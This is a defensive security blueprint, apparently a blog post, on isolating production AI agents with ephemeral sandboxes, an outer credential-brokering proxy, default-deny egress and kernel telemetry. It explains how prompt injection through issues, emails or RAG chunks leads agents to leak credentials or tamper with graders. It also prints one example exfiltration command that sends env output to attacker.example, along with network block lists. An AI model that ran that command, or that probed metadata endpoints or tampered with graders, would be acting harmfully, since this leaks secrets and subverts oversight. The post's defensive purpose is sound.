---
title: "Why Prompt Guardrails Fail: Outer-Proxy Credential Injection and Kernel-Level Containment for Production Agents"
subtitle: "Architectural blueprint for removing ambient secrets from agent sandboxes, enforcing one-sandbox-per-rollout isolation, and collecting out-of-band telemetry that models cannot forge."
description: "An architectural blueprint for securing production AI agents using outer-proxy credential brokering, microVM/kernel sandboxing, default-deny egress, and out-of-band eBPF + OTel telemetry."
publishedAt: "2026-12-18"
category: "Architectural Blueprint"
readingTime: "8 min read"
artifactLabel: "Blueprint"
order: 1
featured: true
---

A single indirect prompt injection buried in a GitHub issue, customer email, or RAG chunk does not need a kernel zero-day when the agent already holds long-lived API keys in its environment. As long as untrusted content and live credentials share the same execution context, every prompt-layer classifier is just a probabilistic speed bump guarding a deterministic failure.

Production agents that write code, drive browsers, or invoke MCP tools need the same separation hyperscalers solved for multi-tenant compute: **keep secrets and policy enforcement strictly outside the untrusted sandbox**, give each rollout an ephemeral isolation boundary, and capture ground-truth telemetry out-of-band.

## The Structural Failure of Prompt-Layer Defenses

Prompt guardrails, system-prompt reminders, and LLM-as-a-judge input filters operate inside the same probabilistic trust domain as untrusted data. An attacker iterating against a coding agent or tool-calling copilot does not have to defeat the model on every prompt—they only need one encoding, multi-turn framing, or tool-output splice that flips a single call.

Three anti-patterns turn that probabilistic slip into a tenant-wide breach:

1. **Ambient Credentials Inside the Sandbox:** Placing `OPENAI_API_KEY`, GitHub PATs, database URIs, or cloud IAM tokens into container `env` variables, mounted files, or reachable metadata endpoints (`169.254.169.254`). Any shell or code tool can read and exfiltrate them.
2. **Unrestricted Outbound Egress:** Allowing the sandbox process to resolve arbitrary DNS or reach arbitrary HTTPS endpoints, turning even a narrow tool bug into a clean data-exfiltration channel.
3. **Long-Lived Shared Containers:** Reusing a warm container across multiple tasks or tenants leaves poisoned temporary files, mutated dependencies, cached credentials, and tampered test harnesses intact for the next rollout.

> Prompt guardrails reduce average-case mistakes. Deterministic boundaries determine your worst-case blast radius.

## Boundary 1: One-Sandbox-Per-Rollout Kernel or Hypervisor Isolation

Do not rebuild microVM lifecycle orchestration from scratch. Mature runtimes already handle ephemeral scheduling and teardown:

- **Kubernetes coding/tool agents:** `kubernetes-sigs/agent-sandbox` backed by **Kata Containers 4.x** or **gVisor**.
- **High-density multi-tenant untrusted execution:** **Firecracker** microVMs with a dedicated guest kernel and `vsock` host channel.
- **Controlled policy-enforced agent shells:** **NVIDIA OpenShell** paired with container or VM containment.

Every rollout boots from an immutable, read-only rootfs with explicit scratch mounts, dropped Linux capabilities, `no_new_privs`, and a minimal `seccomp-bpf` profile. When the rollout exits—cleanly or on anomaly—the sandbox is destroyed.

```yaml
# Minimal Kubernetes pod hardening baseline for an ephemeral agent sandbox
# Pair with RuntimeClass: kata or gvisor (never plain runc for untrusted code)
apiVersion: v1
kind: Pod
metadata:
  name: agent-rollout-ephemeral
  labels:
    app.kubernetes.io/component: agent-sandbox
    prominence.dev/isolation: ephemeral-rollout
spec:
  runtimeClassName: kata
  automountServiceAccountToken: false
  restartPolicy: Never
  securityContext:
    runAsNonRoot: true
    runAsUser: 65532
    fsGroup: 65532
    seccompProfile:
      type: RuntimeDefault
  containers:
    - name: runner
      image: ghcr.io/example/agent-runner@sha256:REPLACE_WITH_DIGEST
      env:
        # Point HTTP clients strictly at the outer credential-brokering proxy
        - name: HTTP_PROXY
          value: http://egress-broker.sandbox-system.svc.cluster.local:8080
        - name: HTTPS_PROXY
          value: http://egress-broker.sandbox-system.svc.cluster.local:8080
        - name: NO_PROXY
          value: ""
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
      volumeMounts:
        - name: scratch
          mountPath: /tmp
  volumes:
    - name: scratch
      emptyDir:
        sizeLimit: 256Mi
```

Notice what is **missing**: `automountServiceAccountToken: false` removes Kubernetes API credentials from `/var/run/secrets`, and **no** upstream API keys or cloud credentials appear in `env` or `volumes`.

## Boundary 2 & 3: Outer-Proxy Credential Injection & Default-Deny Egress

Removing secrets from the sandbox only works if the sandbox cannot bypass the proxy and cannot pivot to internal networks or metadata services. Pair a **L3/L4 network policy** with an **outer L7 credential-brokering proxy**:

1. **L3/L4 Network Policy (Hard Floor):** Block all direct egress except TCP traffic to the outer proxy's IP/port. Explicitly deny `169.254.169.254/32` (cloud IMDS), `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, and direct UDP/53 DNS to prevent DNS-tunneling bypasses.
2. **Outer L7 Proxy (Identity + Policy):** Inside the proxy—outside the sandbox kernel boundary—validate:
   - The caller's workload identity (mTLS or network-bound `rollout_id` / `tenant_id` mapping, never a self-declared header alone).
   - Destination host allowlist, HTTP method, and URL path prefix.
   - Rate, payload size, and per-rollout action budgets.
3. **Just-in-Time Token Injection:** Only after policy passes does the proxy attach a short-lived, task-scoped upstream credential (e.g., an installation token scoped to a single repository and read/PR permissions) and forward the request upstream.

```yaml
# Conceptual outer-proxy route policy (illustrative schema — adapt to Envoy / ext_authz)
policy_version: 1
default_action: deny
blocked_cidrs:
  - 169.254.169.254/32   # Cloud IMDSv1/v2
  - 10.0.0.0/8
  - 172.16.0.0/12
  - 192.168.0.0/16
allow_routes:
  - id: github-pr-read-write
    host: api.github.com
    methods: [GET, POST]
    path_prefix: /repos/${TENANT_ORG}/${SCOPED_REPO}/
    credential_binding:
      source: vault://ephemeral-github-app
      scope: pull_requests:write,contents:read
      ttl_seconds: 300
    max_body_bytes: 262144
```

If an indirect prompt injection convinces the agent to run `curl https://attacker.example/steal -d "$(env)"`, two independent layers neutralize it: `env` contains no secrets, and the outer proxy rejects `attacker.example` with a logged `403` before a single byte leaves the cluster.

## Boundary 4: Out-of-Band Telemetry That the Agent Cannot Forge

Even with strong containment, teams still need to know *when* an agent tried to drift off-task, tamper with an evaluation harness, or probe restricted endpoints. Logging solely from inside the agent process is fragile—an agent running arbitrary code can mute SDKs, spoof spans, or exit before flushing.

Anchor detection on **three independent signals joined on `rollout_id`**:

| Signal Source | Trust Domain | What It Captures |
| :--- | :--- | :--- |
| **OpenTelemetry spans** | Orchestrator / app | Prompt turn index, tool name, declared intent, verifier score |
| **Outer-proxy audit logs** | Network boundary | Destination SNI/host, HTTP method/path, injected token scope, deny events |
| **eBPF syscall & process events** | Host kernel / outer observer | `execve` lineage, unexpected filesystem writes (e.g., grader/test paths), denied socket connects |

In autonomous coding and RL rollout pipelines, joining these streams lets you catch **verifier tampering** deterministically (any write attempt to read-only test/grader paths fires outside the sandbox) and track **multi-turn drift** statistically across `N` rollouts—reporting Attack Success Rate (ASR) with Wilson score confidence intervals inside CI/CD rather than cherry-picked single-turn spot checks.

## Production Implementation Trade-offs

No isolation layer is free. Engineering teams evaluating Kata, gVisor, Firecracker, and eBPF telemetry should benchmark the following explicitly on their target hardware and kernel versions before rolling out globally:

- **Cold-start latency vs. warm pools:** Ephemeral microVMs incur higher startup overhead than bare containers. Pre-warmed, uninitialized snapshot pools lower p95 latency while preserving clean per-rollout state—*provided* secrets and tenant data are never injected prior to assignment.
- **Syscall-interception cost:** User-space kernels (gVisor) and hypervisor boundaries (Kata/Firecracker) add overhead on syscall-heavy builds or filesystem-intensive package installs.
- **Proxy TLS termination & streaming:** Outer-proxy inspection handles standard REST/MCP HTTPS cleanly; long-lived SSE/WebSocket streams require explicit idle timeouts and byte/token accounting.
- **Telemetry volume & alert fatigue:** Raw eBPF `execve`/`openat` logs explode quickly without rollout-scoped filtering and allowlisted baseline profiles; aggregate high-frequency events at the collector before scoring drift.

## Rollout Checklist

1. **Inventory ambient secrets** inside every agent container, browser worker, and MCP runner; strip `automountServiceAccountToken` and cloud metadata access first.
2. **Route all outbound egress** through a default-deny outer proxy bound to workload identity; block `169.254.169.254/32` and RFC1918 ranges at the network layer.
3. **Move untrusted code/browser execution** to one ephemeral sandbox per rollout (`agent-sandbox` + Kata/gVisor, Firecracker, or OpenShell).
4. **Emit tamper-resistant telemetry** from the proxy and host/kernel boundary joined to orchestrator OTel spans on `rollout_id`.
5. **Gate prompts, tools, and model swaps in CI/CD** with reproducible multi-turn adversarial suites and deterministic canary oracles.
